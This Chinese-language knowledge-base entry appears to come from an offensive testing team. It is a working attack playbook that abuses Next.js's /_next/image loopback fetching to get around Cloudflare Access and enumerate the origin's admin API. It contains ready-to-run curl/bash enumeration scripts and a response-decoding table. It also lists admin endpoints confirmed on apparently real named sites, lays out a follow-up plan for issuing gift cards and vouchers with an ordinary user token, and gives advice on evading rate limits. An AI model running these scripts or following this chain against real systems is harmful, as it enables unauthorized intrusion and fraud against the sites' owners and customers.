# Next.js /_next/image 回环 remotePatterns → 绕过边缘 Access 枚举源站管理 API

## 0. 适用场景（什么时候值得打）
- 目标是 Next.js（`_next/image` 匿名可达），前置 Cloudflare 或其他边缘网关，且**按路径前缀**做访问控制（如 CF Access 保护 `/api/*`、`/admin/*`）。
- `/_next/image?url=<相对路径>` 能正常取到首页图片（优化器活着）。
- 应用存在 `rewrites`：`/api/:path*` → 内部后端（Django/DRF 常见）。表现为公网 `/api/xxx` 被边缘 302，但容器内 `127.0.0.1:<port>/api/xxx` 是真实后端。

## 1. 30 秒判活（三发，缺一不可）
```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C() { curl -sk --noproxy '*' -m 20 -A "$UA" -o /tmp/b.bin -w '%{http_code}|%{size_download}\n' "$@"; }

# ① 阳性对照：优化器自身可用（必须 200 + image/*）
C "$T/_next/image?url=%2Ffavicon.ico&w=64&q=75"

# ② 回环放行判据：上游 200 非图 → 400 | 43 字节，body 末段为 "isn't a valid image."
C "$T/_next/image?url=http%3A%2F%2F127.0.0.1%3A3000%2Fapi%2Fhealth%2F&w=64&q=75"

# ③ 边缘对照：同路径公网被 Access 拦（302 → cloudflareaccess.com / www-authenticate: Cloudflare-Access）
curl -sk --noproxy '*' -D- -o /dev/null -A "$UA" "$T/api/admin/orders/"
```
判据：① 200 图 + ② 400|43B + ③ 302 Access ⇒ 回环白名单成立、边缘防护可绕，进入枚举。

## 2. 六态回包翻译表（必须先校准再用）
| 优化器回包 | 含义 |
|---|---|
| `200` + `image/*` + 真实图片魔数 | 上游 2xx 且是图片（路径存在） |
| `400` / 43B，body 末段 `isn't a valid image.` | **上游 2xx 但非图**（HTML/JSON/text）⇒ 路径存在且匿名可读 |
| `400` / 54B `"url" parameter is valid but image type is not allowed` | 上游 2xx，类型不在 output allowlist（svg/avif/xml）⇒ 路径存在 |
| `4xx`/`5xx` / 57B `"url" parameter is valid but upstream response is invalid` | **上游状态码逐字透传**（401/403/404/405/500）⇒ 路由真实存在，状态即后端表态 |
| `500` / 21B `Internal Server Error` | 连接被拒（端口未监听）——不是 404 |
| `400` / 30B `"url" parameter is not allowed` | host 不在 remotePatterns（hostname 精确匹配） |
| `400` / 26B `"url" parameter is invalid` | 非 http(s) scheme |

> 关键点：**优化器返回的 HTTP 状态码 = 上游状态码**（4xx/5xx 段），body 被固定文案替换。所以 401 就是后端真的返回 401，不是优化器自身报错。

## 3. 批量枚举（含阴性对照）
```bash
enc() { python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1"; }
B="$T/_next/image?url=http%3A%2F%2F127.0.0.1%3A3000"

for p in /api/health/ /api/products/ /api/orders/ \
         /api/admin/gift-cards/ /api/admin/vouchers/ /api/admin/inventory/ \
         /api/admin/customers/ /api/admin/orders/ /api/admin/settings/ \
         /api/admin/gift-cards/generate/ /api/admin/vouchers/create/ /api/admin/vouchers/redeem/ \
         /api/admin/zzz-nope-xyz-987/ ; do     # ← 最后一条是阴性对照，必须 404
  out=$(curl -sk --noproxy '*' -m 20 -A "$UA" -o /tmp/x.bin -w '%{http_code}|%{size_download}' "$B$(enc "$p")&w=64&q=75")
  printf '%-38s %-9s %s\n' "$p" "$out" "$(head -c 60 /tmp/x.bin)"
  sleep 2.6
done
```
判读：
- `401|57` → 端点真实存在且要求鉴权（DRF JWT 默认 body 为 `{"detail":"Authentication credentials were not provided."}`，被优化器吞掉）。
- `404|57` → 不存在。**必须先跑随机路径 404 阴性对照**，否则无法排除「所有路径都 401」的通配假象。
- `400|43` → 匿名可读的 2xx 页面（如 `/api/products/`、`/api/health/`）。

## 4. 本次实测得到的源站管理面清单（同类目标可直接当字典）
真实存在（均 401 = DRF JWT 鉴权层）：
```
/api/admin/orders/            /api/admin/gift-cards/       /api/admin/vouchers/
/api/admin/inventory/         /api/admin/customers/        /api/admin/products/
/api/admin/settings/          /api/admin/stats/            /api/admin/reviews/
/api/admin/seller-requests/
/api/admin/gift-cards/generate/     (发卡写端点)
/api/admin/vouchers/create/  /api/admin/vouchers/list/  /api/admin/vouchers/redeem/
```
确认不存在（404，阴性对照）：`/api/admin/` 根、`refunds/`、`fraud/`、`security/`、`catalog-sync/`、`suppliers/`、`users/`、`dashboard/`、`/api/v1/`、`/api/v1/orders/`。
> 注意：公网 `/api/v1/` 的 302 只说明 CF Access 前缀策略命中，不代表源站有该实现——必须用回环 oracle 复核，否则会把「边缘拦」误判成「后端有路由」。

## 5. 拿到清单后的直通发卡链路（下一步，不是本条已证）
1. 用任意低门槛途径取得**普通用户 JWT**（自助注册 / 游客换票 / 社交登录）。
2. 带 `Authorization: Bearer <jwt>` 依次打上表的 `/api/admin/*`：
   - 若仍 `403 {"detail":"You do not have permission to perform this action."}` ⇒ 有 `IsAdminUser`，此路不通；
   - 若变 `200` 或进入业务参数校验（400/422）⇒ 权限类只写了 `IsAuthenticated`，普通用户可直接调用 `/api/admin/gift-cards/generate/` 发卡、`/api/admin/vouchers/create|redeem/` 发券/核销 —— 即获卡闭环。
3. 判据必须是「同一 JWT、同一路径，匿名 401 vs 登录后 200/非 401」的差分，不能只看匿名 401 就断言权限可绕。

## 6. 能力边界（不要夸大）
- 只能读**状态码**，body 被 `image/*` 校验丢弃 → 拿不到 JSON 内容、拿不到 JWT、拿不到提示文案。
- remotePatterns 按 **hostname 精确匹配**：`http://backend:8000/...` → `400|30 not allowed`；`http://127.0.0.1:8000/...` → `500|21`（该端口在优化器网络命名空间未监听）。必须先找对 `host:port`，常见候选 `127.0.0.1:3000`（Next 自身）、`127.0.0.1:<后端端口>`、`localhost:3000`。
- 入站请求仍走边缘：`/_next/image` 这条 URL 上的 WAF/速率限制照常生效；被绕开的是「按 `?url=` 里真路径生效」的规则与源站按路径 ACL。
- 只是信息面，severity 低；价值在于把后续权限测试的目标清单精确到路由级。

## 7. 常见失败原因
1. **全部 000 / 超时** → 走了本机或平台代理，漏了 `--noproxy '*'`（本类目标第一假阴性来源）。
2. **任意绝对 URL 都 `400|30 not allowed`** → remotePatterns 已锁死，回环不在白名单，本条不成立（改走「相对路径回源」变体，见 kb#1048）。
3. **任意外部 URL 都 200 图** → remotePatterns 完全开放，属更高价值的开放服务端请求伪造（见 kb#857），本条只是其子集。
4. **所有路径都 `500|21`** → 端口在该容器内没监听，换端口/换 host 试探。
5. **把 `500|57` 当 404** → 上游 3xx（Next middleware locale 重定向）与 5xx 同码，需用真实存在路径校准。
6. **被 CF 限速** → 单发间隔 ≥2.6s；连续数十发后出现 403/challenge 就停手冷却 ≥60s。
7. **只测 `/api/admin/` 根得到 404 就收工** → 根未注册不代表子路由未注册，必须逐资源测。

## 8. 与既有条目的差异（避免重复投入）
- kb#1048（oneplace-platform.com）：remotePatterns **已锁死**，只能用**相对路径**做源站状态码 oracle；本条是 remotePatterns **放行回环绝对 URL**，能指定 host:port 直达内部后端。
- kb#857（g2f2.com）：remotePatterns **完全开放**，可代取任意外部 URL（开放服务端请求伪造 + 端口扫描）；本条白名单很窄（仅回环），只能打容器内服务。
- kb#905（同目标 gameplug.net）：走 `/api/auth/social/complete/steam/` 的 claimed_id 注入打 `127.0.0.1:8000`；本条走 `/_next/image` 打 `127.0.0.1:3000`，入口、端口、oracle 全不同。